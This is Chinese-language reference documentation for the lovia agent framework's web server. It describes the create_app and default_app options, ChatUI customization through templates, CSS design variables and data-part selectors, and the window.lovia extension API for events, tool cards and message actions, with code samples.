# Web 服务端

Web 包基于 FastAPI。`create_app()` 构建 ASGI 应用，所有服务选项都在这里配置；
`serve()` 负责用 uvicorn 运行它。

```bash
pip install "lovia[web]"
```

```python
from lovia import Agent
from lovia.web import create_app, serve

agent = Agent(name="assistant", model="<model>")
serve(create_app(agent, db_path="lovia.db"), host="127.0.0.1", port=8000)
```

`lovia web init myapp` 生成一个围绕 `create_app` 的起步项目：`app.py` 托管一个带工具的
Agent，`test_app.py` 离线测试它（见[测试 Web 应用](testing.md#测试-web-应用)），`ui/` 是
[页面定制目录](#定制页面)。用 `LOVIA_MODEL=<model> lovia web --app app:app --reload` 运行。

## 两个入口

构建应用的函数有两个，各管一件事：

- **`create_app(agent)`：原样托管你写的 Agent。** 默认值跟随 core，不替你做决定；页面只显示这个 Agent 用得上的部分。
  本页后面讲的都是它。
- **`default_app(...)`：`lovia web` 启动的那个应用**——现成的助手，在浏览器里配置，保存在 home 目录里。
  命令行只是它的一层包装，所以 `lovia web` 能做的它都能做；命令行参数表达不了的，用 `customize`。

```python
from lovia import tool
from lovia.web import default_app, serve


@tool
def order_status(order_id: str) -> str:
    """查询订单。"""
    return "shipped"


def customize(agent):
    return agent.clone(tools=[*agent.tools, order_status])


serve(default_app(workspace=".", customize=customize))
```

| | `default_app()` / `lovia web` | `create_app(agent)` |
| --- | --- | --- |
| Agent | 按 `config.json` 构建：技能、记忆、待办、网页搜索、定时任务、后台子 Agent、工作区 | 你自己的 |
| 设置页（模型、助手、技能、MCP、联网搜索）、模型按钮、首次配置引导 | 有 | 没有，在代码里配置 |
| 项目的 `AGENTS.md` 和 `.agents/skills`，按对话加载 | 有 | 用 `WorkspaceSwitch(agent_for=)` |
| 权限模式按钮 | 启动参数允许的每一种 | 传 `workspaces=WorkspaceSwitch()` |
| 最大轮数 / 追问建议 / 审批超时 | `500` / 开 / 60 秒 | `200` / 关 / 不超时 |
| 聊天记录 | `<home>/lovia.db` | `./.lovia/<agent>.db` |

`default_app(*, home="~/.lovia", workspace=".", readonly=False, lock_workspace=False, db_path=None,
originals=True, customize=None, ...)`：前五个就是命令行的开关（`--home`、`DIR`（`None` 即 `--no-workspace`）、`--readonly`、
`--lock-workspace`、`--db`）。`originals=False` 不保存对话改过的文件之前的版本。其余的——`title`、`budget`、`max_background_runs`、`token`、`auth`、`desktop`、`ui`、`cors_origins`、`lifespan`、`run_deps`、
`tracer`——就是 `create_app` 的同名选项；在设置页保存不会改动它们。

`customize(agent)` 会拿到配置构建出的每个 Agent——助手 `lovia` 和它的后台子 Agent `lovia.sub`——并返回要托管的那个，
名字不能变。启动时调用一次，之后每次在设置页保存都会再调用。用它加工具、插件、hook 或指令片段；基础的 `instructions`
每个对话都会按设置页和项目的 `AGENTS.md` 重新生成，所以替换那段文字不会保留。只想给其中一个加东西，就按 `agent.name` 判断。

不要在这里改 Agent 的 `model`。模型归**设置 → 模型**管：对话自己选的模型、子 Agent 的模型、压缩窗口都按那里的模型档案来算，
hook 里换进来的模型它们都不知道。想在代码里固定模型，就自己构建 Agent，用 `create_app` 托管。

`lovia web --app mymodule:app` 可以托管任一种方式构建的应用，所以定制过的 `default_app` 仍然能用命令行的
`--host`、`--port` 和日志参数。开发时加上 `--reload`，代码一改服务就会重启（见 [CLI 选项](web-ui.md#cli-选项)）。

## `create_app()` 与 `serve()`

`serve(target, *, host="127.0.0.1", port=8000, allowed_hosts=(), **uvicorn_kwargs)` 运行由 `create_app()`
构建的应用；直接传入 Agent（或 `{name: agent}` 映射）时，则按默认选项构建应用，
`serve(agent)` 是最快的启动方式。`log_level`、`ssl_certfile`、`workers`、`root_path`
（[部署在代理后面时](#部署在路径前缀下)）等选项会原样传给 uvicorn。改用其他 ASGI 服务器时，
不必经过 `serve()`。

`create_app(agent_or_agents, ...)` 的选项：

| 选项 | 默认值 | 说明 |
| --- | --- | --- |
| `agent_or_agents` | 必填 | 一个 Agent 或 `{name: agent}` 映射；第一个是默认 Agent，请求没指明时用它 |
| `db_path` / `store` / `session` | `./.lovia/<agent>.db` | Transcript 和聊天元数据存储 |
| `max_turns` / `budget` / `retry` / `context_policy` | `200` / `None` / `None` / `None` | 应用于每个托管 Run 的设置；`max_turns` 也可以是 `{name: n}` 映射，每个 Agent 一个（没列出的用 `200`）。后台子 Agent 任务的 `Subagents` 插件设了自己的 `max_turns` / `budget` 就用插件的，没设就用这里的 |
| `tracer` | `None` | 托管 Run 的 Span 记录器 |
| `titles` / `title_model` | `True` / Agent 模型 | 在后台生成对话标题 |
| `followups` / `followup_model` | `False` / Agent 模型 | 回答结束后生成追问建议（见下文） |
| `transcribe` | `None` | [语音输入](#语音输入)用的语音转文字（实验性） |
| `suspend_after` | `None` | 审批卡片超过指定秒数无人回答时暂停运行：保留 checkpoint、释放槽位，回答卡片后续跑 |
| `question_channel` | `None` | 构造 `ask_human` 工具时用的那个 `HumanChannel`；它的提问会以卡片形式出现在对话里（见[来自 Agent 的提问](web-ui.md#来自-agent-的提问)） |
| `max_background_runs` | `8` | 并发托管 Run；达到上限后，新请求返回 429 |
| `scheduler_poll` | `1.0` | 检查到期[定时任务](#定时任务)的间隔秒数 |
| `wire_subagents` | `True` | 让保持默认执行模式的 `Subagents` Plugin 的任务由服务端托管（见[后台子 Agent](web-ui.md#后台子-agent)）；`False` 时所有 Plugin 保持原样 |
| `workspaces` | `None` | 一个 `WorkspaceSwitch`：每个对话自选目录和权限模式（见[下文](#每个对话的目录和权限模式)） |
| `ui` | `True` | 设为 `False` 时只提供 API；传入 `ChatUI` 可定制内置页面（见下文） |
| `cors_origins` | `None` | 允许跨域访问的浏览器 Origin；不设置时不发送 CORS 响应头 |
| `token` / `auth` | `None` | 使用 Bearer token 保护业务 API，或传入自定义 FastAPI 依赖（见下文） |
| `desktop` | `None` | [在 Finder 中显示 / 用编辑器打开](web-ui.md#图片与文件)，作用于服务端所在的机器：`None` 时应用既没有 `token` 也没有 `auth`（本机 loopback 上的个人应用）才提供，`False` 一律不提供。`True` 与 `token` 或 `auth` 同时传入会被拒绝 |
| `lifespan` | `None` | 你自己资源的生命周期，写法同 `FastAPI(lifespan=...)`（见下文） |
| `run_deps` | `None` | 用页面上下文和请求中的身份，为每次运行构造 `RunContext.deps`（见[运行依赖](#运行依赖)） |
| `title` | `"lovia"` | 页面标题，也是 API 报告的标题 |
| `config_runtime` | `None` | 内部参数：“设置”页的配置接口，由 `default_app()` 传入。不要设置它；需要由“设置”页配置的应用，调用 [`default_app()`](#两个入口) |

`create_app` 自己占用了应用的 FastAPI `lifespan`，用来启停调度器、收尾仍在运行的 Run。
工具要用的资源（数据库连接池、HTTP 客户端）想随应用一起打开和关闭，就把你自己的
lifespan 传给 `lifespan=`。它包在 lovia 的外层：资源在第一个 Run 之前就绪，并且等运行中的
Run 都收尾之后才关闭。你 yield 的 state 会照常出现在 `request.state` 上。

```python
from contextlib import asynccontextmanager

@asynccontextmanager
async def lifespan(app):
    await db.connect()
    yield
    await db.close()

app = create_app(agent, lifespan=lifespan)
```

`ChatUI` 的选项（用于 `ui=ChatUI(...)`）：

| 选项 | 默认值 | 说明 |
| --- | --- | --- |
| `welcome_title` / `welcome_description` | lovia 默认文案（随用户语言） | 欢迎区（空白聊天页）的文案；说明可以是若干短句组成的列表。在这里设的值是一个字符串，所有语言下都显示它；要按语言给文案，就不设这两项，改设 `messages[lang]["welcome.title"]` / `["welcome.description"]`（见[文案与语言](#文案与语言)） |
| `welcome_examples` | `()` | 欢迎区上的示例问题；点击后填入输入框，但不会自动发送 |
| `login_url` | `None` | 使用 `auth=` 时未登录用户的跳转地址（见[认证](#认证)） |
| `assets` | `None` | 你的 UI 目录：`index.html` 覆盖模板、样式表、图片、脚本（见[定制页面](#定制页面)） |
| `scripts` | `()` | 页面启动前导入的 JS 模块，例如组件渲染器（见[扩展脚本](#扩展脚本)） |
| `styles` | `()` | 在内置样式表之后加载的样式表 |
| `logo` / `favicon` | `None` | 替换侧栏标题的图片 / 标签页图标 |
| `messages` | `{}` | 按语言提供的界面文案：覆盖内置文案、新增语言、给自己模板里的元素用（见[文案与语言](#文案与语言)） |
| `default_lang` | `None` | 用户还没在设置里选过语言时使用的语言；`None` 表示跟随浏览器 |

```python
from lovia.web import ChatUI, create_app

app = create_app(
    agent,
    title="Acme",
    ui=ChatUI(welcome_title="问问 Acme", welcome_examples=["总结今天的工单"]),
)
```

Transcript、聊天元数据和 Run 检查点共用同一个 SQLite 文件，并以 **WAL 模式**打开，
使界面的读取不必排在检查点写入之后。已有的数据库会在首次打开时完成迁移。
`<name>.db-wal` 和 `<name>.db-shm` 两个伴随文件只在有连接打开时存在，最后一个连接
关闭时会把 WAL 折回主库 —— 因此从运行中的服务器复制需要三个文件都带上，而已停止的
服务器仍然只留下一个文件。若文件系统不支持共享内存（部分网络挂载），SQLite 会拒绝
WAL 并记录一条警告，同时保留原有的 journal 模式；也可以直接传
`store=ChatStore.sqlite(path, wal=False)` 显式关闭。

端点契约与 `ChatStore` 接口见 [HTTP API](http-api.md)。

## 定制页面

把自己的文件放进一个目录，用 `ChatUI(assets=...)` 指向它。`lovia web init-ui ui` 可以生成一个起步
目录：列出全部 block 的 `index.html`、列出全部设计变量及默认值的 `theme.css`，以及带类型检查的
`extension.js`——内容都是注释掉的，生成后页面不会有任何变化——另有它的[类型声明](#扩展脚本)
`lovia.d.ts`。

```text
ui/
├── index.html    # 可选：继承内置页面，填写其中的 block
├── theme.css
├── logo.svg
├── favicon.png
└── acme.js
```

```python
from lovia.web import ChatUI, create_app

app = create_app(
    agent,
    title="Acme",
    ui=ChatUI(
        assets="ui",
        styles=["theme.css"],
        logo="logo.svg",
        favicon="favicon.png",
        scripts=["acme.js"],
    ),
)
```

lovia 把这个目录挂在 `<app>/ui/` 下。除模板（`*.html`）和以点开头的文件外，目录里的
文件都是公开的；浏览器每次加载都会重新验证，所以改完文件刷新即可看到，不用重启服务。
`scripts`、`styles`、`logo` 和 `favicon` 里的每一项可以是：

- `assets` 里的文件：`"theme.css"`；
- 应用上的路径：`"/brand/theme.css"`，用于你自己提供的文件；部署在
  [路径前缀下](#部署在路径前缀下)时依然有效；
- URL：`"https://cdn.example.com/theme.css"`。

除了这些文件，在内置页面的基础上扩展还靠下面几种公开接口，各管一件事：

| 接口 | 用途 |
| --- | --- |
| [模板 block](#模板-block) | 在固定位置放入自己的内容：链接、输入框旁的控件、公告 |
| [设计变量](#样式) | 颜色、字体、圆角、阴影、间距 |
| [`<html>` 上的 `data-theme`](#样式) | `"light"` 或 `"dark"`，即当前显示的主题：把你的变量和样式限定在某个主题下 |
| [`data-part` 属性](#样式) | 在自己的 CSS 里定位某个区域：隐藏它，或改它的样式 |
| [`data-i18n` key](#文案与语言) | 文案与语言 |
| [`window.lovia`](#扩展脚本) | 你的脚本；调用 API |

其余一切——CSS 类名、元素 id、JavaScript 模块——都属于内部实现，可能随版本变化。
`lovia web contract` 以 JSON 输出这些接口的名字（见[稳定性](stability.md#承诺范围)）。

两个可运行的示例把这些串了起来：`examples/32_web_branding.py` 给页面换上品牌（logo、设计变量、
block、文案、新增语言），`examples/33_web_extensions.py` 通过 `window.lovia` 扩展页面行为
（工具卡片、事件、页面动作）。

### 模板 block

`assets` 里的 `index.html` 会替换内置页面。继承内置页面，只填写需要的 block 即可：

```html+jinja
{# ui/index.html #}
{% extends "lovia/index.html" %}

{% block sidebar_nav %}
<a href="/help" data-i18n="acme.help">Help center</a>
{% endblock %}

{% block welcome %}
{{ super() }}
<p class="acme-notice">今晚 22:00 例行维护。</p>
{% endblock %}

{% block sidebar_footer %}
<a class="signout" href="/logout">退出登录</a>
{% endblock %}
```

| Block | 渲染位置 |
| --- | --- |
| `head` | `<head>` 末尾：meta 标签、预加载 |
| `sidebar_header` | 侧栏顶部；它包住了标题（或 `logo`），填写后两者都会被替换，比如放一个 logo 再配上名字 |
| `sidebar_nav` | 侧栏导航末尾、"定时任务"下方：你自己的链接 |
| `sidebar_footer` | 侧栏底部、"设置"下方：用户菜单、退出登录链接 |
| `topbar_actions` | 顶栏按钮组的最左侧 |
| `composer_actions` | 输入框下方的工具栏里、附件按钮旁：模式切换、选择器 |
| `welcome` | 空白聊天页的内容；`{{ super() }}` 保留默认的标题、说明和示例问题。点"新对话"时页面会恢复它 |
| `body_end` | 应用脚本之后：你自己的脚本 |

`sidebar_nav` 里的链接按内置导航项的样式绘制，指向当前[视图](#视图)的那一个显示为选中。
侧栏折叠后是一列图标：链接里带 `<svg>` 的会作为图标留在那里（加上 `title` 就有悬停提示），
不带的和 `sidebar_header`、`sidebar_footer` 一样，等侧栏展开后再显示。
在模板里引用 `assets` 中的其他文件，用
`{{ url_for('ui-assets', path='banner.png').path }}`，它会带上路径前缀。

### 样式

内置的 `styles.css` 放在名为 `lovia` 的 cascade layer 里。你自己的样式表（不放进任何
layer）中的规则总会压过内置规则，不管选择器的优先级如何，不需要 `!important`。

更换主题时，覆盖 `styles.css` 开头的设计变量。两个主题各有一套取值，所以要分别设置；
直接写在 `:root` 上的变量对两个主题都生效。`--lv-accent-hover`、`--lv-accent-soft`、
`--lv-accent-text` 由 `--lv-accent` 推导，换品牌色通常只需设 `--lv-accent`，需要时再单独覆盖：

```css
/* ui/theme.css */
[data-theme="light"] { --lv-accent: #6d28d9; }
[data-theme="dark"]  { --lv-accent: #a78bfa; }
:root { --lv-sans: "Inter", system-ui, sans-serif; --lv-radius: 8px; }
```

| 变量 | 作用 |
| --- | --- |
| `--lv-bg`、`--lv-surface`、`--lv-surface-2`、`--lv-surface-3`、`--lv-border`、`--lv-border-strong` | 画布、面板、卡片、悬停态及其边框 |
| `--lv-sidebar-surface`、`--lv-sidebar-edge`、`--lv-sidebar-hover`、`--lv-sidebar-active` | 侧栏背景、分隔线，及其列表行悬停、选中时的底色 |
| `--lv-ink`、`--lv-ink-2`、`--lv-muted`、`--lv-muted-2` | 文字，由深到浅 |
| `--lv-accent`、`--lv-accent-hover`、`--lv-accent-soft`、`--lv-accent-text` | 品牌色及其衍生色（后三个默认由 `--lv-accent` 推导） |
| `--lv-on-accent` | 品牌色底上的发送图标颜色。自定义品牌色时，可以按主题调整图标颜色以保证对比度。 |
| `--lv-user-surface`、`--lv-user-border`、`--lv-user-shadow` | 用户消息气泡 |
| `--lv-diagram-paper` | 图表（diagram）底下那张浅色纸，两个主题都用它 |
| `--lv-chart-1`、`--lv-chart-2`、`--lv-chart-3`、`--lv-chart-4`、`--lv-chart-5`、`--lv-chart-6`、`--lv-chart-7`、`--lv-chart-8` | 图表系列颜色 |
| `--lv-chart-text`、`--lv-chart-title`、`--lv-chart-axis`、`--lv-chart-grid` | 图表的标签、标题、坐标轴线和网格线（默认取文字和边框变量） |
| `--lv-warn`、`--lv-warn-soft`、`--lv-warn-border`、`--lv-danger`、`--lv-danger-hover`、`--lv-danger-soft`、`--lv-danger-border`、`--lv-ok` | 状态色；`-soft` 和 `-border` 是警告、错误的浅色底和边框，`--lv-danger-hover` 是危险按钮的悬停色 |
| `--lv-shadow-xs`、`--lv-shadow-sm`、`--lv-shadow-md`、`--lv-shadow-lg` | 阴影，从轻微浮起到浮层面板 |
| `--lv-float-bg`、`--lv-float-border` | 菜单和弹出层的磨砂底色与边框 |
| `--lv-sans`、`--lv-mono`、`--lv-serif` | 字体（设置 → 外观里选衬线时，消息正文用 `--lv-serif`） |
| `--lv-radius-xs`、`--lv-radius-sm`、`--lv-radius`、`--lv-radius-lg`、`--lv-radius-xl` | 圆角 |
| `--lv-t-fast`、`--lv-t-med`、`--lv-t-slow`、`--lv-ease` | 过渡时长及其缓动曲线 |
| `--lv-sidebar-w`、`--lv-rail-w`、`--lv-topbar-h`、`--lv-content-w` | 侧栏宽度、侧栏收起成图标栏时的宽度、顶栏高度、对话区的阅读宽度 |

要定位某个区域，就选它的 `data-part`：

```css
[data-part="chat-menu"] { display: none; }                                /* 去掉顶栏的"⋯"对话菜单 */
[data-part="tool"][data-tool="read_process_output"] { display: none; }   /* 隐藏某个工具的卡片 */
[data-part="turn"][data-role="user"] .lv-bubble { border-radius: 4px; }
```

页面自己的类名都以 `lv-` 开头、变量都以 `--lv-` 开头，所以扩展里的工具类框架（比如 Tailwind 的
`.table`、`--radius-sm`）不会误改页面样式。类名本身仍是内部实现，定位区域请用 `data-part`。

| 区域 | `data-part` |
| --- | --- |
| 侧栏 | `sidebar`、`sidebar-header`、`sidebar-toggle`、`sidebar-nav`、`new-chat`、`schedules`、`settings`、`sessions-label`、`sessions-search`、`sessions` |
| 顶栏 | `topbar`、`chat-title`、`topbar-actions`、`origin`（分支对话里回到它分出来的那个对话）、`chat-schedules`（接着这个对话运行的定时任务；有才显示）、`parent`（子任务的对话里返回主对话）、`chat-menu`（当前对话的置顶 / 重命名 / 分支 / 导出 / 删除）、`files-toggle` |
| 视图 | `view`（打开的[视图](#视图)画在这个容器里） |
| 对话区 | `transcript`、`welcome`、`turn`（带 `data-role="user"` 或 `"assistant"`）、`tool`（带 `data-tool="<工具名>"` 和 `data-status`：`running`、`awaiting`（等待用户，比如在提问），之后是 `done` 或 `error`）、`activity`（连续的思考 / 工具步骤折叠成的一行摘要，运行中显示最新一步；始终折叠，除非用户展开）、`message-actions`（一条消息的[操作](#消息操作)；每个按钮带 `data-action="<id>"`）、`files-changed`（回复末尾的卡片：这条回复的调用写过的文件） |
| 输入框 | `composer`、`todo-panel`（输入框上方的计划行：Agent 当前在做的一步，点开是完整的 [todo 列表](todo.md)）、`task-approvals`（这个对话的子任务在等的审批，在这里回答）、`mcp-pending`（项目自带、还待开启或关闭的 MCP 服务器）、`background-strip`（输入框上方的一行字：后台任务的状态，点击打开后台任务页签）、`read-only-note`（子任务的对话里，代替输入框的那行说明）、`composer-tools`（输入栏左端：`attach` 和 `composer_actions` 块）、`attach`、`agent-chip`（新对话用哪个 Agent；多于一个时才显示）、`composer-end`（输入栏右端：上下文圆环、停止和发送）、`context-ring` |
| 其他 | `files-panel`、`background-list`（面板的后台任务页签：这个对话的任务和命令）；设置面板里的 `language`（语言那一行） |

隐藏某个工具的卡片不会连带隐藏它的审批请求：审批卡片是单独渲染的。

### 文案与语言

界面自带英文和中文。`ChatUI(messages=...)` 可以修改文案、新增语言，也可以给自己模板里的
元素提供文案：

```python
ui = ChatUI(
    default_lang="zh",
    messages={
        "en": {"composer.placeholder": "Ask Acme anything…", "acme.help": "Help center"},
        "zh": {"composer.placeholder": "问问 Acme…", "acme.help": "帮助中心"},
        "ja": {"composer.placeholder": "何でも聞いてください…", "nav.newChat": "新しいチャット"},
    },
)
```

- key 见 `lovia/web/static/js/core/i18n/en.js`（`nav.newChat`、`composer.placeholder` 等）。如果在界面
  自带的前缀下写了一个界面没有的 key（拼错了，或者新版本改了名），浏览器 console 里会有警告。
- 界面没带的语言（上例的 `ja`）会出现在设置的语言列表里；缺少的文案回退到英文。
- 自己前缀下的 key（`acme.help`）通过 `data-i18n`（文本）、`data-i18n-title`、
  `data-i18n-aria` 和 `data-i18n-placeholder` 给模板里的元素提供文案。当前语言没有对应
  文案时，元素保留自己原本的文字。
- `default_lang` 在用户于设置里选择语言之前生效，选"自动"即回到它。想让用户固定使用一种
  语言，就设置它并隐藏语言选项：`[data-part="language"] { display: none; }`。
- 脚本自带的文案改用 [`lovia.addMessages`](#扩展脚本) 添加。

### 扩展脚本

`ChatUI(scripts=[...])` 列出的 ES 模块会在页面**启动之前**导入，所以它们注册的内容（比如
[组件渲染器](#ui-组件)、[工具卡片](#工具卡片)）在首次渲染时就已就位。脚本通过 `window.lovia`
和页面打交道，这是页面唯一公开的脚本接口；其余模块都属于内部实现。0.9.360 之后它们按功能分进了
子目录，[Web UI 模块](web-js-layout.md)列出了每个旧路径对应的新路径。

| `window.lovia` | 说明 |
| --- | --- |
| `version` | 提供页面的 lovia 版本，用于特性检测 |
| `ready` | 应用启动结束时兑现的 promise：页面已就绪，首次的对话列表请求和 URL 指定的对话都已加载完（或失败），URL 指定的[视图](#视图)已打开。页面发现用户未登录时一直挂起 |
| `state` | 冻结的快照：`sessionId`（新对话为 null）、`agent`、`theme`、`lang`、`busy`（是否有运行正在流式输出）、`view`（打开的[视图](#视图)，没有时为 null）、`workspaceRoot`（对话的[目录](#每个对话的目录和权限模式)，新对话为它选定的目录；对话没有目录时为 null）、`mode`（对话运行所用的[权限模式](#每个对话的目录和权限模式)：`"readonly"`、`"coding"`、`"trusted"`，未知时为 null）、`model`（对话运行所用的模型 id，未知时为 null）。需要最新值时重新读取；字段不变时读到的是同一个对象，变了会有 `state` [事件](#事件) |
| `on(event, fn)` | 监听[事件](#事件)；返回一个取消监听的函数 |
| `send(text)` | 以用户身份发送 `text`；有运行在进行时，会排队到下一轮 |
| `setDraft(text)` | 把 `text` 放进输入框，由用户修改后发送 |
| `newChat()` / `openChat(id)` | 打开一个新对话 / 打开对话 `id`，并关闭视图 |
| `toast(text, { type, timeout, action })` | 短暂提示；`type` 为 `"info"`（默认）或 `"error"`；`timeout` 为 1–2147483647 毫秒，`0` 表示一直显示到被点掉；`action: { label, run }` 加一个按钮，点击时运行 `run` 并关闭提示 |
| `fetch(path, init)` | 用来请求应用路由（你自己的，或 [HTTP API](http-api.md) 的）的 `fetch`：`path` 以 `/` 开头，会加上[路径前缀](#部署在路径前缀下)；遇到 401 时走页面的登录处理 |
| `url(path)` | 应用内路径对应的 URL，已加上路径前缀，用于 `<img src>`、`EventSource`、链接 |
| `t(key, params)` | 当前语言下的界面文案，包括你[自己的 key](#文案与语言) |
| `addMessages(lang, strings)` | 由脚本为 `lang` 添加或覆盖界面文案，效果同 [`ChatUI(messages=)`](#文案与语言)，但不会新增语言：页面没有的语言，文案会被保留但不会显示。带标记（`data-i18n` 等）且 key 在其中的元素会立即换上新文案；其他已经画出的文字不变，所以请在脚本顶层调用 |
| `registerRenderer(kind, renderer)` / `getRenderer(kind)` | [UI 组件](#ui-组件) |
| `registerToolCard(name, card)` | [工具卡片](#工具卡片) |
| `registerMessageAction(id, action)` / `refreshMessageActions()` | [消息操作](#消息操作) |
| `registerCommand(name, command)` | [命令](#命令) |
| `registerView(id, view)` / `openView(target)` / `closeView()` | [视图](#视图) |
| `provideContext(key, fn)` | 把 `key` 加进运行开始时的上下文，发送时读取 `fn()` 的值，见[运行依赖](#运行依赖) |

所有 `register*` 调用、`provideContext` 和 `addMessages` 都会返回一个撤销函数，用法和 `on` 一样。撤销后，会恢复同一个
key 下被它替换掉的那一项（比如你包装过的内置渲染器、更早注册的视图）；不管按什么顺序撤销，结果都对。

所有 `register*` 调用都按同一规则检查传入的对象：不认识的字段会抛出 `TypeError` 并指出字段名（像
`snapshop` 这样的拼写错误会立刻报错，而不是被悄悄忽略）；保存的是一份冻结的浅拷贝，之后再改你的对象
不会有任何影响，`getRenderer` 返回的也是这份冻结的拷贝。请传普通对象（类的实例会被拒绝），状态放在闭包里，
不要放在对象上。

```js
// ui/acme.js
const { lovia } = window;

lovia.ready.then(() => {
  console.info(`Acme extensions on lovia ${lovia.version}`);
});

// 模板在 composer_actions block 里放的按钮。
document.getElementById('acme-summarize')?.addEventListener('click', () => {
  lovia.send(lovia.t('acme.summarizePrompt'));
});
```

不要在脚本顶层 `await lovia.ready`：页面要等你的脚本加载完才启动，两边会互相等待，直到下面说的
5 秒上限。加载失败的脚本会弹出错误提示，页面不带它照常启动。5 秒后仍在加载的脚本不再阻塞启动，
它会继续加载，加载完再注册。脚本是你自己的代码，拥有页面的全部权限，所以第三方代码请放进
`assets` 自托管，不要直接引用别人的 CDN。

想要编辑器补全和类型检查，可以引用 lovia 自带的类型声明。`lovia web init-ui` 会把它复制到你的
目录里，名为 `lovia.d.ts`，所以引用用的是相对路径，提交到仓库后在哪台机器上都有效；升级 lovia 后，
用 `lovia web init-ui ui --types` 更新这份副本。它和 `assets` 里的其他文件一样会被公开访问，这没有
影响：lovia 自己的静态文件里本来就公开了同一个文件。

```js
// @ts-check
/// <reference path="./lovia.d.ts" />
```

这个文件把每个公开类型都声明为以 `Lovia` 为前缀的全局类型——`LoviaApi`、`LoviaRenderer`、
`LoviaToolCard`、`LoviaView`、`LoviaCommand` 等——而且不依赖别的文件，所以 TypeScript 项目
（strict、不开 `allowJs`）也可以直接把它加进来。

### 事件

事件描述的是屏幕上这个页面的动静，`lifecycle` 则转述服务端的通知。抛出异常的监听器会被记录下来，不影响其他监听器。

| 事件 | payload | 触发时机 |
| --- | --- | --- |
| `chat` | `{ sessionId }` | 屏幕上换了一个对话（`null` 表示新对话）；新对话首次保存时也会触发 |
| `agent` | `{ agent }` | 用户切换了 agent |
| `run-start` | `{ sessionId }` | 一次运行开始在对话里流式输出：用户发送，或刷新后重新接上 |
| `run-end` | `{ sessionId, status, usage }` | 对话不再流式输出这次运行。`status`：`done`（已回答）、`error`、`cancelled`（用户停止）、`detached`（用户切换了对话或连接断开，服务端可能还在运行）或 `waiting`（运行因审批卡片而暂停，回答卡片即可续跑）。`usage` 是已回答运行的 token 用量，否则为 `null` |
| `theme` | `{ theme }` | 浅色或深色主题生效 |
| `view` | `{ view }` | 打开了一个[视图](#视图)（如 `'exec/perf'`），或回到了对话（`null`） |
| `state` | 新的 `lovia.state` | `lovia.state` 的某个字段变了。一起发生的变化只触发一次，在页面当前任务结束后发出——排在这次变化引起的上述事件之后 |
| `lifecycle` | `{ event, data }` | 服务端[生命周期事件流](http-api.md#生命周期事件)的一个事件，在页面自己处理完之后转发：`event` 是事件名（`run_finished`、`session_created` 等；不认识的请忽略），`data` 是它的 payload。`event: 'open'`（`data: null`）表示事件流（重新）连上了，断开期间发生的事没有补发——请重新拉取你展示的数据。事件流断开时不会有事件；页面改用轮询时（没有 `EventSource`，或浏览器放弃了事件流）也不会有 |

```js
lovia.on('run-end', ({ status, usage }) => {
  if (status === 'done') analytics.track('reply', { tokens: usage?.total_tokens });
});
lovia.on('lifecycle', ({ event }) => {
  if (event === 'open' || event === 'run_finished') refreshDashboard();
});
```

### 工具卡片

每次工具调用都显示为一张卡片：一行写着名字和参数，展开后是参数和结果。`registerToolCard`
可以改变某个工具卡片的呈现方式——适合你无法控制的工具（比如 MCP 服务器），也适合面向终端用户的
部署：`order_status(id: …)` 对他们没有意义。lovia 自带的工具已经这样显示——「读取文件 a.md」
「$ ls -la」「搜索网页 “…”」——你注册的卡片（包括 `'*'` 兜底）优先于它们：

```js
// 代替 name(args) 的一行摘要，作用于所有没有专属卡片的工具；返回 null 交给下一层
// （lovia 自带工具有自己的一行），最后才是 name(args)。
const labels = { order_status: '正在查询订单' };
lovia.registerToolCard('*', { summary: (tool) => labels[tool.name] ?? null });

lovia.registerToolCard('web_search', {
  summary: (tool) =>
    tool.status === 'done' ? `已搜索「${tool.args?.query}」` : `正在搜索「${tool.args?.query}」…`,
  // 绘制卡片主体；`tool` 每次变化都会重新调用。
  render(el, tool) {
    if (tool.status !== 'done') return;
    const list = document.createElement('ol');
    for (const hit of JSON.parse(tool.result).results ?? []) {
      const link = document.createElement('a');
      link.href = hit.url;
      link.target = '_blank';
      link.textContent = hit.title; // 不要用 innerHTML：工具输出不可信
      const item = document.createElement('li');
      item.append(link);
      list.append(item);
    }
    el.replaceChildren(list);
  },
});
```

| `card` 字段 | 说明 |
| --- | --- |
| `summary(tool)` | 代替 `name(args)` 的一行摘要；返回 `null` 或 `undefined` 时依次交给 `'*'` 卡片、lovia 自带的一行、`name(args)`。鼠标悬停时显示它代表的调用 |
| `render(el, tool, ctx)` | 把卡片主体画进 `el`。约定和[组件渲染器](#ui-组件)相同（`ctx`、可选的清理函数），原始结果仍可通过 "Source" 开关查看 |
| `snapshot(tool, ctx)` | 用于对话 HTML 导出的静态 HTML |

- `tool` 是这次调用的冻结快照：`id`、`key`（这张卡片自己的编号，在页面内唯一——有的服务商会复用 `id`）、`name`、`args`（已解析；超过 256 KB 或无法解析时没有）、
  `status`（`running`、`awaiting` 等待用户、`done`、`error`）、`result`（结束后的输出文本）、
  `isError`、`images`。它每次变化，卡片的函数都会重新调用。
- 工具名的专属卡片优先于 `'*'` 卡片，而且逐个字段回退：只有 `summary` 的卡片仍会用 `'*'` 卡片的
  `render`。
- 结果本身是 [UI 组件](#ui-组件)的，仍按那个组件绘制；卡片的 `summary` 照样生效。
- 隐藏某个工具的卡片是 CSS 的事（`[data-part="tool"][data-tool="…"]`，见[样式](#样式)），
  不归注册的卡片管。
- 以 `lovia.` 开头的 kind 归 lovia 自己使用：`registerRenderer` 和 `ui_result` 都会拒绝。

### 消息操作

`registerMessageAction(id, action)` 在消息底部的复制按钮旁加一个按钮：给回答评分、举报、存到笔记……
lovia 不保存这些数据，由操作去调用你自己的路由：

```js
const ratings = new Map(); // ref → 'up' | 'down'，屏幕上这个对话的评分

lovia.registerMessageAction('rate-up', {
  label: '回答得好',
  icon: '👍',
  when: (msg) => msg.role === 'assistant' && msg.ref !== null,
  pressed: (msg) => ratings.get(msg.ref) === 'up',
  async run(msg) {
    const res = await lovia.fetch('/feedback', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ session_id: msg.sessionId, ref: msg.ref, rating: 'up' }),
    });
    if (!res.ok) throw new Error('评分保存失败'); // 以提示框显示
    ratings.set(msg.ref, 'up');
    lovia.refreshMessageActions(); // 画成按下状态
  },
});
```

| `action` 字段 | 说明 |
| --- | --- |
| `label` | 悬停提示和无障碍名称 |
| `icon` | 内置图标名、SVG 标记，或 emoji 之类的文字；不提供时显示 `label` |
| `when(msg)` | 这条消息是否显示该操作；不提供时所有消息都显示 |
| `pressed(msg)` | 按钮是否画成按下状态（`aria-pressed`），比如已经给过的评分 |
| `run(msg)` | 点击时调用；可以是 async，结束前按钮处于禁用状态。抛出的错误以提示框显示 |

